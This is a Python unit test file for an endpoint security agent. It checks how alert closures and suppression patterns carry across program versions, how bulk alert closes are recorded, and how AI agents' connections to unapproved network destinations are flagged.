        self.assertFalse(self.closed(a, b, tech_b=("T1555",)), "a different technique")
        self.assertFalse(self.closed(a, b + " 2"), "a different file")
        others = ({"category": "developer-id", "team": "AAAAAAAAAA"}, {"category": "adhoc"}, {"category": "unsigned"},
                  {"category": "invalid"}, {"category": "apple"}, {"category": "signed"}, {"category": "unknown"},
                  {"category": "developer-id"}) if MAC else ({"category": "modified"}, {"category": "packaged"})
        for sig in others:
            self.assertFalse(self.closed(a, b, sig_b=sig), sig)
            self.assertTrue(self.closed(a, a, sig_b=sig), "the same path is the same program, as before 1.18.4")

    def test_two_projects_are_not_two_versions(self):
        home = "/Users/u" if MAC else "/home/u"
        for x, y in (("2026.01-sales", "2026.02-finance"), ("2026.01", "2026.02"), ("1.2.3", "1.2.4"),
                     ("1.2.3-sales", "1.2.4-finance")):
            for place in (home + "/reports/%s/bin/export", home + "/Documents/%s/bin/export", "/opt/%s/bin/export",
                          "/srv/reports/%s/bin/export", home + "/Downloads/%s/x", "/tmp/%s/x", "/private/tmp/%s/x", "/Volumes/%s/x"):
                self.assertFalse(self.closed(place % x, place % y), (place, x, y))
        for x, y in (("2026.01-sales", "2026.02-finance"), ("2026.01", "2026.02"), ("1.2.3-sales", "1.2.4-finance"), ("docs", "src")):
            self.assertFalse(self.closed(self.A % x, self.A % y), (x, y))
        self.assertFalse(self.closed((self.B % "1.2.3").replace("Claude", "One").replace("Tool", "One"),
                                     (self.B % "1.2.4").replace("Claude", "Two").replace("Tool", "Two")), "two apps")

    def test_closures_from_before_are_signed_again(self):
        a, b = self.A % "149.0.7827.201", self.A % "158.0.8127.108"
        with tempfile.TemporaryDirectory() as d:
            path = os.path.join(d, "t.json")
            with open(path, "w") as f:                                  # a signature some earlier version wrote
                json.dump({"proc:1": {"status": "closed", "substatus": "Benign", "sig": "psig:old", "ts": 1},
                           "proc:3": {"status": "closed", "substatus": "Malicious", "sig": "x", "app_sig": "y", "ts": 1}}, f)
            s = agent.TriageStore(path)
            det = {"exe": a, "cmdline": "x", "signature": self.SIG}
            self.assertTrue(s.backfill_sigs(lambda nid: ("process", det, ["T1036"])))
            self.assertEqual(s.effective("proc:2", "process", dict(det, exe=b), ["T1036"])["status"], "closed")
            self.assertFalse({"sig", "app_sig"} & set(s.data["proc:3"]), "only benign closures cover anything")
            self.assertFalse(s.backfill_sigs(lambda nid: ("process", det, ["T1036"])), "nothing left to change")

    def sample(self, exe, **f):
        return {"type": "process", "fields": dict({"exe": exe, "label": "x"}, **f)}

    def matches(self, spec, exe, label="x"):
        return agent.rule_node_matches(spec, {"type": "process", "label": label, "detail": {"exe": exe}})

    def test_suggested_suppression_matches_any_version_and_nothing_else(self):
        v = [self.sample(self.A % x) for x in ("1.2.3", "1.2.4")]
        for samples in (v, v[:1], v[::-1]):
            spec, _ = agent.suggest_suppression_spec("d", "l", samples)
            for x in ("200.1.1.1", "1.2.3", "v3.0.0-beta.1", "1.2.5/b86f1352acdc"):
                self.assertTrue(self.matches(spec, self.A % x), x)
            for x in ("docs", "2026.02-finance", "1.2.3-sales", "1.2.3/docs", "", "1.2.3/../.."):
                self.assertFalse(self.matches(spec, self.A % x), x)
            self.assertFalse(self.matches(spec, self.A % "200.1.1.1" + "2"))
            self.assertFalse(self.matches(spec, "/tmp" + self.A % "200.1.1.1"))

    def test_a_suggestion_covers_every_sample_in_any_order(self):
        s = [self.sample(self.B % x) for x in ("2.1.335/b86f1352acdc", "2.1.337")]
        for samples in (s, s[::-1]):
            spec, _ = agent.suggest_suppression_spec("d", "l", samples)
            self.assertTrue(any(c["op"] == "regex" for c in spec["conditions"]))
            for x in samples:
                self.assertTrue(self.matches(spec, x["fields"]["exe"]), x)
        with mock.patch.object(agent, "version_pattern", lambda p: "^wrong$"):
            self.assertIsNone(agent.suggest_suppression_spec("d", "l", s)[0], "one that misses its samples isn't offered")

    def test_only_fields_that_hold_a_path(self):
        for field in ("cmdline", "name"):
            s = [self.sample("/opt/x", **{field: self.A % x}) for x in ("1.2.3", "1.2.4")]
            spec, _ = agent.suggest_suppression_spec("d", "l", s)
            self.assertNotIn(field, [c["field"] for c in spec["conditions"]])

    PATHS = [A % "149.0.7827.201", A % "v1.2.3-rc.1", A % "2026.01", A % "docs", A % "1.2.3/b86f1352acdc", A % "1.2.3/docs",
             B % "2.1.335/b86f1352acdc", B % "1.2.3" + " (x) [y] {z} $a+b^c|d?e*.f", "/tmp/1.2.3/x", "/opt/1.2.3/x", "", "x",
             B % "1.2.3" + "/Downloads/a", B % "1.2.3" + "a" * 600, A % "1.2.3" + "\nb"]

    def test_a_pattern_names_one_program(self):
        for p in self.PATHS:
            pat = agent.version_pattern(p)
            if pat:
                self.assertLessEqual(len(pat), 500)
                for q in self.PATHS:
                    self.assertEqual(bool(re.search(pat, q)), agent.version_pattern(q) == pat, (p, q))

    def test_the_console_builds_the_same_pattern(self):
        with open(os.path.join(ROOT, "index.html"), encoding="utf-8") as f:
            page = f.read()
        for name, text in (("VERSION_PLACES", agent.VERSION_PLACES), ("VERSION_NAME", agent._VERSION_NAME),
                           ("BUILD_NAME", agent._BUILD_NAME)):
            self.assertIn("const %s=String.raw`%s`;" % (name, text), page)
        self.assertIn("const VERSION_FIELDS=new Set(%s);" % json.dumps(list(agent.VERSION_FIELDS)).replace('"', "'").replace(", ", ","), page)
        jsc = "/System/Library/Frameworks/JavaScriptCore.framework/Versions/A/Helpers/jsc"
        if not os.path.exists(jsc):
            self.skipTest("no JavaScript engine here; the texts are the same")
        code = page[page.index("const VERSION_PLACES="):page.index("function suppressFields(full){")]
        out = subprocess.run([jsc, "-e", code + "print(JSON.stringify(%s.map(versionPattern)));" % json.dumps(self.PATHS)],
                             capture_output=True, text=True, timeout=60)
        self.assertEqual(json.loads(out.stdout), [agent.version_pattern(p) for p in self.PATHS])

    def test_the_block_is_the_same_in_both_agents(self):
        other = os.path.join(ROOT, "linux", "agent.py") if MAC else os.path.join(os.path.dirname(ROOT), "agent.py")
        if not os.path.exists(other):
            self.skipTest("the other agent isn't here")
        cut = re.compile(r"# >>> version folders.*?# <<< version folders", re.S)
        with open(other, encoding="utf-8") as a, open(os.path.join(ROOT, "agent.py"), encoding="utf-8") as b:
            self.assertEqual(cut.search(a.read()).group(), cut.search(b.read()).group())


class Lifecycle(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.TemporaryDirectory()
        self.addCleanup(self.dir.cleanup)
        self.path = os.path.join(self.dir.name, "l.json")

    def test_a_bulk_close_is_recorded_with_one_write(self):
        lc = agent.AlertLifecycle(self.path)
        saves = []
        real = lc._save
        lc._save = lambda: (saves.append(1), real())
        lc.on_status_many(["a", "b", "c"], "closed", "Benign", "n")
        self.assertEqual(len(saves), 1)
        again = agent.AlertLifecycle(self.path)
        self.assertEqual({(r["status"], r["substatus"], bool(r["closed_ms"])) for r in again.data.values()}, {("closed", "Benign", True)})
        lc.on_status("d", "closed")
        self.assertEqual(len(saves), 2, "ordinary saves work again afterward")

    def test_earlier_bulk_closes_are_taken_over(self):
        lc = agent.AlertLifecycle(self.path)
        for i in "abc":
            lc.data[i] = dict(lc._stub(i))
        n = lc.adopt_closures({"a": {"status": "closed", "substatus": "Benign", "ts": 1700000000},
                               "b": {"status": "investigating", "ts": 1}, "zz": {"status": "closed"}})
        self.assertEqual(n, 1)
        self.assertEqual((lc.data["a"]["status"], lc.data["a"]["closed_ms"]), ("closed", 1700000000000))
        self.assertEqual({lc.data[i]["status"] for i in "bc"}, {"open"})


class NewAgentDestinations(unittest.TestCase):
    def conf(self, **d):
        sev = d.pop("severity", "medium")
        return agent._plan_confidence({"type": "ai-access", "severity": sev, "detail": dict({"finding": "dest-unapproved"}, **d)}, False)

    def reach(self, c, *addrs):
        c._gather_destinations = lambda *a, **k: [
            {"agent": "claude", "dest": a, "kind": "ip", "raddr": a, "rport": "443", "new_since_baseline": True,
             "pids": [1], "exe": "/opt/claude"} for a in addrs]
        c._collect()
        return {n["id"]: n["detail"]["addresses"] for n in c.snapshot()
                if n["detail"].get("finding") == "dest-unapproved"}

    def test_one_alert_a_day_until_it_is_closed(self):
        home = tempfile.mkdtemp()
        with mock.patch.object(agent, "_ai_home", lambda: home), mock.patch.object(agent, "collect_processes", dict), \
                mock.patch.object(agent, "collect_network", dict):
            c = agent.AISurfaceCollector(enabled=True, baseline_file=os.path.join(home, "b.json"))
            c._collect()                                                        # the first pass only learns
            a, b = "203.0.113.7", "198.51.100.9"
            nid, = self.reach(c, a, b)
            self.assertEqual(self.reach(c, a, b, "192.0.2.5")[nid], [a, b, "192.0.2.5"])
            store = agent.TriageStore(os.path.join(home, "t.json"))
            c.is_closed = store.closed_by_operator
            store.set(nid, "closed", agent.AUTO_CLOSE_SUB)
            self.assertIn("100.20.0.1", self.reach(c, "100.20.0.1")[nid])       # auto-triage doesn't start a new one
            store.set(nid, "closed", "Benign")
            self.assertEqual(self.reach(c, "45.60.0.1").get(nid + ".2"), ["45.60.0.1"])

    def test_new_is_not_enough_to_cut_it(self):
        orig, agent._case_promotion = agent._case_promotion, lambda n: 1
        try:
            n = {"type": "ai-access", "severity": "medium", "detail": {"finding": "dest-unapproved", "raddr": "1.2.3.4"}}
            self.assertEqual(agent._plan_confidence(n), 2)
            self.assertIsNone(agent.recommend_response(n))
            n["detail"]["policy"] = "denied"
            self.assertEqual(agent._plan_confidence(n), 3)
            n["detail"].update(policy="unknown", ioc=[{"feed": "x"}])
            self.assertGreaterEqual(agent._plan_confidence(n), 3)
        finally:
            agent._case_promotion = orig

    def test_older_baselines_still_count(self):
        k = agent.AISurfaceCollector._dest_key
        self.assertEqual(k("claude|1.2.3.4"), k("claude|1.2.3.99"))
        self.assertNotEqual(k("claude|1.2.3.4"), k("claude|1.2.4.4"))
        self.assertNotEqual(k("claude|1.2.3.4"), k("codex|1.2.3.4"))
        self.assertEqual(k("claude|api.x.example"), "claude|api.x.example")
        self.assertEqual(k("claude|1.2.3.0/24"), "claude|1.2.3.0/24")


if __name__ == "__main__":
    unittest.main(verbosity=2)
